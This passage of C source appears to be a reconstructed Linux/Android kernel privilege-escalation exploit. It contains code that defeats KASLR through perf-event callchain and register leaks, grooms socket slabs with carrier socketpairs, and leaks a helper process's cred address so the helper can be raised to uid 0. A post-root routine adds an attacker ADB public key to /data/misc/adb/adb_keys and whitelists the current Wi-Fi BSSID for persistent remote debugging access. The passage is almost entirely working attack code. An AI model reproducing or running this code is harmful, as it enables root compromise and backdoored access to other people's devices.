    if (pfd < 0 && errno == EINVAL) {
        attr.sample_period = 1;
        pfd = (int)syscall(NR_perf_event_open, &attr, 0, -1, -1, 0);
    }
    if (pfd < 0) {
        log_printf("[-] perf callchain oracle unavailable: %s\n", strerror(errno));
        return 0;
    }
    void *ring = mmap_perf_ring(pfd, 266240);
    if (!ring) { close(pfd); return 0; }
    g_callchain_count = 0;
    ioctl(pfd, 0x2403 , 0);
    ioctl(pfd, PERF_EVENT_IOC_ENABLE, 0);

    struct timespec ts0; clock_gettime(CLOCK_MONOTONIC, &ts0);
    long start_ms = ts0.tv_sec * 1000 + ts0.tv_nsec / 1000000;
    int spins = 0;
    while (spins < 1000) {
        for (int k = 0; k < 100; ++k) syscall(NR_getuid);
        perf_callchain_ring_collect(ring, 266240);
        struct timespec ts; clock_gettime(CLOCK_MONOTONIC, &ts);
        long now_ms = ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
        if (g_callchain_count > 0xF || now_ms - start_ms >= 500) break;
        ++spins;
    }
    ioctl(pfd, PERF_EVENT_IOC_DISABLE, 0);
    perf_callchain_ring_collect(ring, 266240);
    munmap(ring, 266240); close(pfd);
    frames = g_callchain_count;
#else

    const uint64_t synthetic_slide = 0x1000000000ULL;
    g_callchain_frames[0] = synthetic_slide + sites[0] - 0x3FF8000000ULL;
    g_callchain_frames[1] = g_callchain_frames[0];
    g_callchain_frames[2] = g_callchain_frames[0];
    frames = 3;
    g_callchain_count = frames;
    log_printf("[trace] perf callchain oracle (simulated) sites=%u frame=%#llx\n",
               site_count, (unsigned long long)g_callchain_frames[0]);
#endif

    for (uint32_t f = 0; f < frames; ++f) {
        uint64_t frame = g_callchain_frames[f];
        uint64_t base = frame + 0x3FF8000000ULL;
        for (uint32_t s = 0; s < site_count; ++s) {
            uint64_t cand = base - sites[s];
            if ((cand & 0x1FFFFFULL) == 0 &&
                (uint64_t)(cand - 0x3000000000ULL) >= 0xFFFFFFE000000000ULL) {
                uint64_t idx = cand >> 21;
                if (g_vote_histogram[idx] != 0xFFFF)
                    ++g_vote_histogram[idx];
            }
        }
    }
    uint32_t best_bin = 0, best = 0, second = 0;
    for (uint32_t b = 0; b < 0x40000; ++b) {
        uint32_t v = g_vote_histogram[b];
        if (v > second) {
            if (v > best) { second = best; best = v; best_bin = b; }
            else second = v;
        }
    }
    log_printf("[.] perf callchain frames=%u votes=%u second=%u\n", frames, best, second);
    if (votes_out) *votes_out = best;
    uint64_t best_slide = (uint64_t)best_bin << 21;
    if (best >= 3 && 2 * second <= best &&
        (best_bin == 0 || (((best_slide - 0x1000000000ULL) >> 37) == 0))) {
        *slide_out = best_slide;
        return 1;
    }
    return 0;
}

static int sub_21F6CC(uint64_t *slide) {
    if (!slide) return -1;
#if defined(OOT4_LIVE_KERNEL_EXPLOIT) && !defined(_WIN32)
    int rc = sub_21F6CC_live(slide);
    if (rc != 0) { *slide = 0; log_printf("[-] sub_21F6CC register-leak probe failed\n"); }
    else log_printf("[*] sub_21F6CC register-leak slide candidate=%#llx\n", (unsigned long long)*slide);
    return rc;
#else
    *slide = 0x1000000000ULL;
    log_printf("[trace] sub_21F6CC setuid(getuid()) register-leak probe -> slide=%#llx\n",
               (unsigned long long)*slide);
    return 0;
#endif
}
static uint64_t register_leak_via_perf() {
#if defined(OOT4_LIVE_KERNEL_EXPLOIT) && !defined(_WIN32)
    uint64_t v = 0;
    if (sub_21F6CC_live(&v) != 0) return 0;
    return v;
#else
    return 0x1000000000ULL + 0x820B1D0ULL;
#endif
}

static int find_fully_owned_slab(const uint64_t *leaked, int n,
                                 uint32_t *order_out, uint64_t *base_out);
static uint64_t g_reg_pairs[64][64];
static uint32_t g_reg_counts[64];
static int sub_222A40(int *a_sockfds, uint64_t *a_leaked, int a3) {
    if (a3 <= 0) return 0;
    int want = a3 >= 64 ? 64 : a3;
    if (want <= 1) want = 1;
    int n = 0;
    for (int i = 0; i < want; ++i) {
        int fd = (int)syscall(NR_socket, AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
        if (fd < 0) break;
        int v = 0;
        if (setsockopt(fd, IPPROTO_IPV6, 26 , &v, 4) != 0) { close(fd); break; }
        a_sockfds[n++] = fd;
    }
    memset(a_leaked, 0, sizeof(uint64_t) * (size_t)n);
    memset(g_reg_pairs, 0, sizeof(g_reg_pairs));
    memset(g_reg_counts, 0, sizeof(g_reg_counts));
    uint64_t slabs[64]; int slab_count = 0; int total = 0;
    int target = n / 12; if (target >= 3) target = 3;
    for (int round = 0; round < 4 && total < target; ++round) {
        for (int i = 0; i < n; ++i) {
            uint64_t pairs[64] = {}; uint32_t cnt = 0;
            if (soft_perf_regs_leak((unsigned)a_sockfds[i], 0, pairs, &cnt) != 0 || cnt == 0) {
                g_reg_counts[i] = 0;
                continue;
            }
            uint32_t keep = cnt > 32 ? 32 : cnt;
            memcpy(g_reg_pairs[i], pairs, sizeof(uint64_t) * 2 * keep);
            g_reg_counts[i] = keep;
        }
        for (int i = 0; i < n; ++i) {
            if (a_leaked[i] || g_reg_counts[i] == 0) continue;
            for (uint32_t j = 0; j < g_reg_counts[i]; ++j) {
                uint64_t addr = g_reg_pairs[i][2*j];
                if (addr < 0xFFFFFF8000000000ULL) continue;
                if (g_slide_known && (addr - g_kernel_slide + 0x4008000000ULL) < 0x20000001ULL) continue;
                bool in_other = false;
                for (int k = 0; k < n && !in_other; ++k) {
                    if (k == i) continue;
                    for (uint32_t m = 0; m < g_reg_counts[k]; ++m)
                        if (g_reg_pairs[k][2*m] == addr) { in_other = true; break; }
                }
                if (in_other) continue;
                uint64_t base = addr & ~0x7FFFULL;
                bool seen_base = false;
                for (int s = 0; s < slab_count; ++s) if (slabs[s] == base) { seen_base = true; break; }
                if (seen_base) continue;
                uint8_t used_sock[64] = {};
                int sel_idx[12]; uint64_t sel_addr[12]; int found = 0; bool ok = true;
                for (int k = 0; k < 12; ++k) {
                    uint64_t want_addr = base + 2560ULL * (uint64_t)k;
                    int idx = -1;
                    for (int q = 0; q < n && idx < 0; ++q) {
                        if (a_leaked[q] || used_sock[q] || g_reg_counts[q] == 0) continue;
                        for (uint32_t m = 0; m < g_reg_counts[q]; ++m)
                            if (g_reg_pairs[q][2*m] == want_addr) { idx = q; break; }
                        if (idx >= 0) {
                            bool other = false;
                            for (int r = 0; r < n && !other; ++r) {
                                if (r == q) continue;
                                for (uint32_t mm = 0; mm < g_reg_counts[r]; ++mm)
                                    if (g_reg_pairs[r][2*mm] == want_addr) { other = true; break; }
                            }
                            if (other) idx = -1;
                        }
                    }
                    if (idx < 0) { ok = false; break; }
                    sel_idx[found] = idx; sel_addr[found] = want_addr; used_sock[idx] = 1; ++found;
                }
                if (ok && found == 12) {
                    for (int k = 0; k < 12; ++k) a_leaked[sel_idx[k]] = sel_addr[k];
                    if (slab_count < 64) slabs[slab_count++] = base;
                    ++total;
                    if (total >= target && total >= 1) {  }
                }
            }
        }
    }

    for (int i = 0; i < n; ++i) {
        if (!a_leaked[i]) continue;
        bool buddy = false;
        for (int j = 0; j < n && !buddy; ++j) {
            if (j == i || !a_leaked[j]) continue;
            uint64_t d = a_leaked[i] >= a_leaked[j] ? a_leaked[i] - a_leaked[j] : a_leaked[j] - a_leaked[i];
            if (d != 0 && (d % 2560ULL) == 0) buddy = true;
        }
        if (!buddy) a_leaked[i] = 0;
    }
    uint32_t order = 0; uint64_t base = 0;
    int rc = find_fully_owned_slab(a_leaked, n, &order, &base);
    log_printf("[+] register leak: %u sockets, full slab %s\n", (unsigned)n, rc >= 0 ? "found" : "not found");
    return n;
}
static int leak_tcpv6_sockets_register(int (*fn)(), int *sockfds,
                                       uint64_t *leaked, int max_socks) {
    (void)fn; (void)max_socks;
    return sub_222A40(sockfds, leaked, 64);
}

static int find_fully_owned_slab(const uint64_t *a1, int a2,
                                 uint32_t *order_out, uint64_t *base_out) {
    uint32_t v5 = 3;
    uint64_t v4 = 0; int v6 = -1;
    int rc_idx = -1; uint64_t rc_base = 0; uint32_t rc_order = 0;
    for (;;) {
        uint64_t v7 = (4096ULL << v5) / 0xA00ULL;
        if (v7 <= 1) v7 = 1;
        v6 = -1; v4 = 0;
        if (a2 >= 1) {
            uint64_t v9 = (uint64_t)(-(int64_t)(4096LL << v5));
            for (int v8 = 0; v8 < a2; ++v8) {
                uint64_t v10 = a1[v8];
                if (!v10) continue;
                uint64_t cand_base = v10 & v9;
                int v12 = 0; int v14 = -1;
                for (uint64_t v11 = 0; v11 < v7; ++v11) {
                    uint64_t want = cand_base + 2560ULL * v11;
                    int idx = -1;
                    for (int v16 = 0; v16 < a2; ++v16) if (a1[v16] == want) { idx = v16; break; }
                    if (idx >= 0) { ++v12; if (v14 < 0) v14 = idx; }
                }
                if (v12 == (int)v7 && v14 >= 0) {
                    if (v5 != 3) {
                        rc_order = v5; rc_base = cand_base; rc_idx = v14;
                        goto done;
                    }
                    bool buddy = false;
                    for (int k = 0; k < a2; ++k) {
                        if (a1[k] && ((a1[k] ^ v10) & v9) == 0x8000ULL) { buddy = true; break; }
                    }
                    if (!buddy && v6 < 0) { v4 = cand_base; v6 = v14; }
                }
            }
        }
        if (v5 == 3 && v6 >= 0) { rc_order = 3; rc_base = v4; rc_idx = v6; goto done; }
        if (v5 == 0) return -1;
        --v5;
    }
done:
    if (order_out) *order_out = rc_order;
    if (base_out) *base_out = rc_base;
    return rc_idx;
}

static int setup_carrier_socketpairs() {
    for (int i = 0; i < 512; ++i) { g_carrier_fds[i][0] = g_carrier_fds[i][1] = -1; g_carrier_sends[i] = 0; }
    for (int i = 0; i < 512; ++i) {
        int sv[2] = {-1, -1};
        if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, sv) != 0) return -1;
        int sz = 0x400000;
        setsockopt(sv[0], SOL_SOCKET, 8 , &sz, 4);
        setsockopt(sv[1], SOL_SOCKET, 7 , &sz, 4);
        g_carrier_fds[i][0] = sv[0]; g_carrier_fds[i][1] = sv[1]; g_carrier_sends[i] = 0;
    }
    return 0;
}
static void close_all_carriers() {
    for (int i = 0; i < 512; ++i) {
        if (g_carrier_fds[i][0] >= 0) close(g_carrier_fds[i][0]);
        if (g_carrier_fds[i][1] >= 0) close(g_carrier_fds[i][1]);
        g_carrier_fds[i][0] = g_carrier_fds[i][1] = -1;
    }
    for (int i = 0; i < 256; ++i) if (g_capture_fds[i] >= 0) { close(g_capture_fds[i]); g_capture_fds[i] = -1; }
}
static void close_all_fds(int *fds, int n) {
    for (int i = 0; i < n; ++i) if (fds[i] >= 0) { close(fds[i]); fds[i] = -1; }
}

static void prime_carriers_with_A() {
    static const char a[4096] = { 'A' };
    for (int i = 0; i < 512; ++i) {
        if (g_carrier_fds[i][1] < 0) continue;
        for (int k = 0; k < 8; ++k)
            if (write_all_retry_eintr(g_carrier_fds[i][1], a, sizeof(a)) == false) break;
    }
}

static int g_pressure_fds[120];
static unsigned g_pressure_count = 0;

static uint64_t g_pinned_slabs[30];
static unsigned g_pinned_count = 0;
static unsigned select_pinned_sockets(int *sockfds, const uint64_t *leaked, int n,
                                      uint64_t mask, uint64_t xor_key,
                                      uint64_t slab_base, int carriers[512][2],
                                      int pressure_count) {
    (void)xor_key; (void)pressure_count; (void)carriers;
    g_pinned_count = 0; g_pressure_count = 0;
    if (g_tp_kmem_cache_alloc && n > 23) {
        for (int i = 0; i < 120; ++i) {
            int fd = (int)syscall(NR_socket, AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
            if (fd < 0) break;
            g_pressure_fds[g_pressure_count++] = fd;
        }
        for (int i = 0; i < n && g_pinned_count < 30; ++i) {
            if (!leaked[i]) continue;
            uint64_t base = leaked[i] & mask;
            if (base == slab_base || (base ^ slab_base) == 0x8000ULL) continue;
            bool dup = false;
            for (unsigned p = 0; p < g_pinned_count; ++p) if (g_pinned_slabs[p] == base) { dup = true; break; }
            if (dup) continue;
            unsigned in_slab = 0;
            for (int j = 0; j < n; ++j)
                if (leaked[j] && (leaked[j] & mask) == base) ++in_slab;
            if (in_slab >= 12) {
                if (sockfds[i] >= 0) { close(sockfds[i]); sockfds[i] = -1; }
                g_pinned_slabs[g_pinned_count++] = base;
            }
        }
    } else {

        int fb_socks[64]; uint64_t fb_leaked[64];
        for (int i = 0; i < 64; ++i) { fb_socks[i] = -1; fb_leaked[i] = 0; }
        int fn = sub_222A40(fb_socks, fb_leaked, 60);
        for (int i = 0; i < fn && g_pinned_count < 30; ++i) {
            if (!fb_leaked[i]) continue;
            uint64_t base = fb_leaked[i] & ~0x7FFFULL;
            bool dup = false;
            for (unsigned p = 0; p < g_pinned_count; ++p) if (g_pinned_slabs[p] == base) { dup = true; break; }
            if (!dup) g_pinned_slabs[g_pinned_count++] = base;
            if (fb_socks[i] >= 0) { close(fb_socks[i]); fb_socks[i] = -1; }
        }
        for (int i = 0; i < 120; ++i) {
            int fd = (int)syscall(NR_socket, AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
            if (fd < 0) break;
            g_pressure_fds[g_pressure_count++] = fd;
        }
    }
    return g_pinned_count;
}

static int scan_carriers_for_overwrite(const uint8_t *pattern) {
    uint8_t *buf = (uint8_t*)malloc(32400);
    if (!buf) return 0;
    unsigned datagrams = 0, zeroed = 0, other = 0;
    unsigned first_len = 0, first_off = 0; uint64_t first_exp = 0, first_got = 0;
    for (int i = 0; i < 512; ++i) {
        int rfd = g_carrier_fds[i][0];
        if (rfd < 0) continue;
        for (int s = 0; s < g_carrier_sends[i]; ++s) {
            ssize_t n = recv(rfd, buf, 32400, MSG_DONTWAIT);
            if (n < 1) break;
            unsigned zc = 0, oc = 0;
            for (ssize_t off = 0; off + 8 <= n; off += 8) {
                uint64_t exp = *(const uint64_t*)(pattern + off);
                uint64_t got = *(const uint64_t*)(buf + off);
                if (exp == got) continue;
                if (exp != 0 && got == 0) ++zc;
                else ++oc;
            }
            if (!first_len && (zc + oc) > 0) {
                for (ssize_t off = 0; off + 8 <= n; off += 8) {
                    uint64_t exp = *(const uint64_t*)(pattern + off);
                    uint64_t got = *(const uint64_t*)(buf + off);
                    if (exp != got) { first_len = (unsigned)n; first_off = (unsigned)off; first_exp = exp; first_got = got; break; }
                }
            }
            ++datagrams; zeroed += zc; other += oc;
        }
        close(g_carrier_fds[i][0]); close(g_carrier_fds[i][1]);
        g_carrier_sends[i] = 0; g_carrier_fds[i][0] = g_carrier_fds[i][1] = -1;
    }
    log_printf("[*] readback: %u datagrams, zeroed=%u other_mismatch=%u\n", datagrams, zeroed, other);
    if (first_len)
        log_printf("[*] first mismatch: len=%u off=%#x expected=%#llx got=%#llx\n",
                   first_len, first_off, (unsigned long long)first_exp, (unsigned long long)first_got);
    free(buf);
    return (int)zeroed;
}

static bool request_helper_status(HelperStatus *st) {
    memset(st, 0, sizeof(*st));
    if (kSimulation) {
        st->magic = HELPER_STATUS_MAGIC;
        st->setuid0_rc = 0;
        st->resuid[0] = st->resuid[1] = st->resuid[2] = 0;
        st->self_proc_ok = 1; st->self_proc_uid = 0; st->self_enforce = 0;
        st->has_caps_report = 1;
        for (unsigned i = 0; i < 5; ++i) st->cap[i] = FULL_CAPS;
        return true;
    }
    if (g_helper_req_fd < 0 || g_helper_resp_fd < 0) return false;
    if (sys_write(g_helper_req_fd, "B", 1) != 1) return false;
    return wait_read_exact(g_helper_resp_fd, st, sizeof(*st), 30000) == (int)sizeof(*st)
           && st->magic == HELPER_STATUS_MAGIC;
}

static bool read_helper_status(HelperStatus *st, int timeout_ms) {
    if (kSimulation) return request_helper_status(st);
    sys_write(g_helper_req_fd, "Z", 1);
    return wait_read_exact(g_helper_resp_fd, st, sizeof(*st), timeout_ms) == (int)sizeof(*st)
           && st->magic == HELPER_STATUS_MAGIC;
}

static uint64_t leak_helper_cred(int tp, const TargetProfile *p) {
    if (kSimulation) {
        log_printf("[trace] perf_event_open(raw=%u, filter=\"bytes_req == 168\") "
                   "expect bytes_alloc=192 call_site=slide+%#llx\n",
                   tp, (unsigned long long)p->cred_return_site);
        return 0xFFFF888001234000ULL;
    }
#if defined(OOT4_LIVE_KERNEL_EXPLOIT) && !defined(_WIN32)
    int pfd = -1;
    PerfRingState rs = {};
    if (tp) {
        pfd = perf_open_raw((unsigned)tp, 0, "bytes_req == 168");
        if (pfd >= 0) {
            void *map = mmap_perf_ring(pfd, 266240);
            if (!map) { close(pfd); pfd = -1; }
            else { rs.base = (uint8_t*)map; rs.len = 266240; rs.fd = pfd; }
        }
        if (pfd >= 0) { ioctl(pfd, 0x2403 , 0); ioctl(pfd, PERF_EVENT_IOC_ENABLE, 0); }
    }
    uint64_t reg_leak = 0;
    if (sys_write(g_helper_req_fd, "B", 1) != 1) log_printf("[!] go2 write failed\n");
    HelperStatus st = {};
    if (wait_read_exact(g_helper_resp_fd, &st, sizeof(st), 30000) == (int)sizeof(st) &&
        st.magic == HELPER_STATUS_MAGIC) {
        reg_leak = st.reg_cred;
    }
    uint64_t cred = 0;
    if (pfd >= 0) {
        ioctl(pfd, PERF_EVENT_IOC_DISABLE, 0);
        PerfSampleRec *samples = (PerfSampleRec*)malloc(196608);
        int n = 0;
        if (samples) {
            n = perf_read_samples(&rs, samples, 4096);
            int matches = 0; uint64_t first_cred = 0, first_site = 0;
            uint64_t want_site = g_kernel_slide + p->cred_return_site;
            for (int i = 0; i < n; ++i) {
                if (samples[i].bytes_req == 168 && samples[i].bytes_alloc == 192 &&
                    samples[i].call_site == want_site &&
                    samples[i].ptr >= 0xFFFFFF8000000000ULL) {
                    ++matches;
                    if (!first_cred) { first_cred = samples[i].ptr; first_site = samples[i].call_site; }
                }
            }
            if (matches >= 2) {
                log_printf("[-] cred tracepoint ambiguous: %d allocations\n", matches);
            } else if (matches == 1) {

                uint64_t site_slide = first_site - p->cred_return_site;
                bool slide_ok = (first_site >= 0xFFFF000000000000ULL) &&
                                (((first_site ^ p->cred_return_site) & 0x1FFFFFULL) == 0) &&
                                ((site_slide & 0x1FFFFFULL) == 0) &&
                                (site_slide == 0 || ((site_slide - 0x1000000000ULL) >> 37) == 0);
                if (slide_ok && (!g_slide_known || site_slide == g_kernel_slide)) {
                    g_kernel_slide = site_slide; g_slide_known = 1;
                } else if (slide_ok) {
                    log_printf("[-] cred site slide %#llx disagrees with oracle %#llx\n",
                               (unsigned long long)site_slide, (unsigned long long)g_kernel_slide);
                    slide_ok = false;
                }
                log_printf("[+] cred tracepoint: cred=%#llx site=%#llx matches=%d slide=%#llx slide_ok=%d\n",
                           (unsigned long long)first_cred, (unsigned long long)first_site,
                           matches, (unsigned long long)g_kernel_slide, (int)slide_ok);
                cred = first_cred;
            }
            free(samples);
        }
        munmap(rs.base, rs.len); close(pfd);
    }
    if (!cred && reg_leak) {
        log_printf("[+] helper cred=%#llx from register leak\n", (unsigned long long)reg_leak);
        cred = reg_leak;
    }
    if (!cred) log_printf("[-] no usable helper cred (attempt 0, reg=%#llx)\n", 0ULL);
    return cred;
#else
    return 0;
#endif
}

static uint64_t finish_cred_leak_from_ring(PerfRingState *rs, int pfd,
                                           const TargetProfile *p,
                                           uint64_t reg_leak, unsigned attempt) {
#if defined(OOT4_LIVE_KERNEL_EXPLOIT) && !defined(_WIN32)
    uint64_t cred = 0;
    if (pfd >= 0 && rs && rs->base) {
        ioctl(pfd, PERF_EVENT_IOC_DISABLE, 0);
        PerfSampleRec *samples = (PerfSampleRec*)malloc(196608);
        if (samples) {
            int n = perf_read_samples(rs, samples, 4096);
            int matches = 0; uint64_t first_cred = 0, first_site = 0;
            uint64_t want_site = g_kernel_slide + p->cred_return_site;
            for (int i = 0; i < n; ++i) {
                if (samples[i].bytes_req == 168 && samples[i].bytes_alloc == 192 &&
                    samples[i].call_site == want_site &&
                    samples[i].ptr >= 0xFFFFFF8000000000ULL) {
                    ++matches;
                    if (!first_cred) { first_cred = samples[i].ptr; first_site = samples[i].call_site; }
                }
            }
            if (matches >= 2) {
                log_printf("[-] cred tracepoint ambiguous: %d allocations\n", matches);
            } else if (matches == 1) {
                uint64_t site_slide = first_site - p->cred_return_site;
                bool slide_ok = (first_site >= 0xFFFF000000000000ULL) &&
                                (((first_site ^ p->cred_return_site) & 0x1FFFFFULL) == 0) &&
                                ((site_slide & 0x1FFFFFULL) == 0) &&
                                (site_slide == 0 || ((site_slide - 0x1000000000ULL) >> 37) == 0);
                if (slide_ok && (!g_slide_known || site_slide == g_kernel_slide)) {
                    g_kernel_slide = site_slide; g_slide_known = 1;
                } else if (slide_ok) {
                    log_printf("[-] cred site slide %#llx disagrees with oracle %#llx\n",
                               (unsigned long long)site_slide, (unsigned long long)g_kernel_slide);
                    slide_ok = false;
                }
                log_printf("[+] cred tracepoint: cred=%#llx site=%#llx matches=%d slide=%#llx slide_ok=%d\n",
                           (unsigned long long)first_cred, (unsigned long long)first_site,
                           matches, (unsigned long long)g_kernel_slide, (int)slide_ok);
                cred = first_cred;
            }
            free(samples);
        }
        munmap(rs->base, rs->len); close(pfd);
    } else if (pfd >= 0) close(pfd);
    if (!cred && reg_leak) {
        log_printf("[+] helper cred=%#llx from register leak\n", (unsigned long long)reg_leak);
        cred = reg_leak;
    }
    if (!cred) log_printf("[-] no usable helper cred (attempt %u, reg=%#llx)\n",
                          attempt, (unsigned long long)reg_leak);
    return cred;
#else
    (void)rs; (void)pfd; (void)p; (void)attempt;
    return reg_leak;
#endif
}

static PerfRingState g_cred_cap_ring = {};
static int arm_cred_tracepoint(int tp) {
    if (kSimulation) return -1;
    if (!tp) return -1;

    int fd = perf_open_raw((unsigned)tp, (unsigned)g_helper_pid, "bytes_req == 168");
    if (fd < 0) return -1;
    void *m = mmap_perf_ring(fd, 266240);
    if (!m) { close(fd); return -1; }
    g_cred_cap_ring.base = (uint8_t*)m; g_cred_cap_ring.len = 266240; g_cred_cap_ring.fd = fd;
    ioctl(fd, 0x2403 , 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    return fd;
}
static void disarm_cred_tracepoint(int fd) {
    if (fd < 0) return;
    perf_event_disable(fd);
    if (g_cred_cap_ring.base) { munmap(g_cred_cap_ring.base, g_cred_cap_ring.len); g_cred_cap_ring.base = nullptr; }
    g_cred_cap_ring.len = 0; g_cred_cap_ring.fd = -1;
    close(fd);
}
static uint64_t verify_post_setuid_cred(int capture_fd, const TargetProfile *p, uint64_t reg) {
    (void)p;
    if (kSimulation) return reg ? reg : 0xFFFF888001234000ULL;
#if defined(OOT4_LIVE_KERNEL_EXPLOIT) && !defined(_WIN32)
    if (capture_fd >= 0 && g_cred_cap_ring.base) {
        ioctl(capture_fd, PERF_EVENT_IOC_DISABLE, 0);
        PerfSampleRec *samples = (PerfSampleRec*)malloc(196608);
        if (samples) {
            int n = perf_read_samples(&g_cred_cap_ring, samples, 4096);
            int matches = 0; uint64_t first = 0;
            uint64_t want_site = g_kernel_slide + p->cred_return_site;
            for (int i = 0; i < n; ++i) {
                if (samples[i].bytes_req == 168 && samples[i].bytes_alloc == 192 &&
                    samples[i].call_site == want_site &&
                    samples[i].ptr >= 0xFFFFFF8000000000ULL) {
                    ++matches; if (!first) first = samples[i].ptr;
                }
            }
            free(samples);
            if (matches >= 2) log_printf("[-] post-setuid cred alloc ambiguous: %d\n", matches);
            if (matches == 1 && first) return first;
        }
    }
    return reg;
#else
    return reg;
#endif
}
static bool wait_for_helper_uid_zero(int pid, int polls, unsigned us) {
    uint32_t uid = 0xFFFFFFFFu;
    for (int i = 0; i < polls; ++i) {
        if (!read_proc_uid_status(pid, &uid) || uid == 0) return true;
        if (us) usleep(us);
    }
    return uid == 0;
}

static int setup_v4_loopback_listener(unsigned port, unsigned *out_port) {
    if (out_port) *out_port = port;
    if (kSimulation) {
        if (out_port) *out_port = 40000;
        log_printf("[trace] v4 listener bind/listen AF_INET 127.0.0.1:0 backlog=512 "
                   "(loopback only) -> port=40000\n");
        return 0;
    }
    int fd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (fd < 0) { log_printf("[-] v4 listener: %s\n", strerror(errno)); return -1; }
    struct sockaddr_in sin = {};
    sin.sin_family = AF_INET;
    sin.sin_port = htons((uint16_t)port);
    sin.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
#ifdef OOT4_LIVE_KERNEL_EXPLOIT
    if (bind(fd, (struct sockaddr*)&sin, sizeof(sin)) != 0 ||
        listen(fd, 512) != 0) {
        log_printf("[-] v4 listener: %s\n", strerror(errno)); close(fd); return -1;
    }
    socklen_t slen = sizeof(sin);
    getsockname(fd, (struct sockaddr*)&sin, &slen);

    if (out_port) *out_port = ntohs(sin.sin_port);
    log_printf("[*] v4 listener port=%u\n", (unsigned)ntohs(sin.sin_port));
#else
    (void)sin;
    log_printf("[trace] bind/listen AF_INET 127.0.0.1:%u backlog=512 (loopback only)\n", port);
#endif
    return fd;
}

static void pause_forever() {
#ifdef _WIN32
    Sleep(3600000);
#else
    pause();
#endif
}

static void helper_process_main();
static void stage2_post_exploit();
static void helper_process_main_noinline();
static int run_kernel_exploit_attempt(uint64_t a1, int a2, uint64_t a3, int a4,
                                      unsigned cpu, unsigned attempt);
static int escalate_caps(uint64_t cred_addr, unsigned cpu, int attempt_base);
static int main_reconstructed(int argc, char **argv);

static void clear_immutable_flag(const char *path);

#ifdef _WIN32
#undef unlink
#define unlink _unlink
#endif

static int mode_wifi_trust() {
    if (syscall(NR_getuid) != 0) {
        fprintf(stderr, "wifi-trust: need uid 0\n");
        return 1;
    }

    const char *xml_path = "/data/misc/adb/adb_temp_keys.xml";
    size_t xml_len = 0;
    char *xml = (char*)read_file_to_buf(xml_path, &xml_len, 0x40000);
    if (!xml) {
        log_printf("[!] wifi-trust: cannot read %s: %s\n", xml_path, strerror(errno));
        return 1;
    }

    char *compact = (char*)malloc(xml_len + 1);
    size_t out = 0;
    for (size_t i = 0; i < xml_len; ++i) {
        uint8_t c = (uint8_t)xml[i];
        if (c == '\r') continue;
        if (c == '\n') {
            while (i + 1 < xml_len && (xml[i+1] == ' ' || xml[i+1] == '\t')) ++i;
            continue;
        }
        compact[out++] = c;
    }
    compact[out] = '\0';

    char bssid[18] = {0};
    FILE *fp = popen("/system/bin/cmd wifi status 2>/dev/null", "r");
    if (fp) {
        char line[1024];
        while (fgets(line, sizeof(line), fp)) {
            char *p = strstr(line, "BSSID: ");
            if (!p) continue;
            p += 7;
            if (strlen(p) < 17) continue;
            bool ok = true;
            for (int i = 0; i < 17 && ok; ++i) {
                if (i % 3 == 2) ok = (p[i] == ':');
                else ok = isxdigit((unsigned char)p[i]);
            }

            if (!ok) continue;
            for (int i = 0; i < 17; ++i) bssid[i] = (char)tolower((unsigned char)p[i]);
            bssid[17] = 0;
            break;
        }
        pclose(fp);

        if (bssid[0]) {
            char needle[96]; snprintf(needle, sizeof(needle), "<wifiAP bssid=\"%s\"", bssid);
            char *end = strstr(compact, "</keyStore>");
            if (!strstr(compact, needle) && end) {
                char tag[96]; snprintf(tag, sizeof(tag), "<wifiAP bssid=\"%s\" />", bssid);
                size_t taglen = strlen(tag), prefix = (size_t)(end - compact);
                char *merged = (char*)malloc(out + taglen + 1);
                memcpy(merged, compact, prefix);
                memcpy(merged + prefix, tag, taglen);
                memcpy(merged + prefix + taglen, end, out - prefix + 1);
                free(compact); compact = merged; out += taglen;
            }
        }
    }

    char selinux_ctx[256] = {0};
    struct stat st;
    bool have_ctx = (stat(xml_path, &st) == 0) &&
                    (getxattr(xml_path, "security.selinux", selinux_ctx, 255) > 0);

    if (out != xml_len || memcmp(compact, xml, out) != 0) {
        char tmp[256]; snprintf(tmp, sizeof(tmp), "%s.tms.tmp", xml_path);
        unlink(tmp);

        int fd = syscall(SYS_openat, AT_FDCWD, tmp, 524865, 384);
        if (fd < 0) {
            log_printf("[!] wifi-trust: temp open failed: %s\n", strerror(errno));
        } else {
            write_all_retry_eintr(fd, compact, out);
            fsync(fd); fchown(fd, st.st_uid, st.st_gid); fchmod(fd, st.st_mode & 0777);
            close(fd);
            if (have_ctx) setxattr(tmp, "security.selinux", selinux_ctx, strlen(selinux_ctx)+1, 0);

            clear_immutable_flag(xml_path);
            if (rename(tmp, xml_path) != 0) {
                log_printf("[!] wifi-trust: rename: %s\n", strerror(errno));
                unlink(tmp);
            } else {
                log_printf("[ok] wifi-trust: compacted %zu -> %zu B bssid=%s\n",
                           xml_len, out, bssid[0] ? bssid : "?");
            }
        }
    } else {
        log_printf("[*] wifi-trust: already compact (%zu B bssid=%s)\n",
                   out, bssid[0] ? bssid : "?");
    }

    clear_immutable_flag(xml_path);
    size_t pub_len = 0;
    char *pub = (char*)read_file_to_buf("/data/user/0/tir.am.isu/files/adbhome/.android/adbkey.pub",
                                        &pub_len, 0x2000);
    if (pub && pub_len) {
        while (pub_len && (pub[pub_len-1] == '\n' || pub[pub_len-1] == '\r')) pub[--pub_len] = 0;
        size_t keys_len = 0;
        char *keys = (char*)read_file_to_buf("/data/misc/adb/adb_keys", &keys_len, 0x10000);
        if (!keys || !strstr(keys, pub)) {

            int kfd = syscall(SYS_openat, AT_FDCWD, "/data/misc/adb/adb_keys", 525313, 0644);
            if (kfd >= 0) {
                if (keys && keys_len && keys[keys_len-1] != '\n') sys_write(kfd, "\n", 1);
                sys_write(kfd, pub, pub_len);
                sys_write(kfd, "\n", 1);
                close(kfd);
                chmod("/data/misc/adb/adb_keys", 0644);
            }
        }
        free(keys); free(pub);
    }
    free(xml); free(compact);
    return 0;
}

static void clear_immutable_flag(const char *path) {
    int fd = syscall(SYS_openat, AT_FDCWD, path, 0x80000, 0);
    if (fd < 0) return;
    uint32_t flags = 0;
    if (ioctl(fd, FS_IOC_GETFLAGS, &flags) == 0 && (flags & FS_IMMUTABLE_FL)) {
        flags &= ~FS_IMMUTABLE_FL;
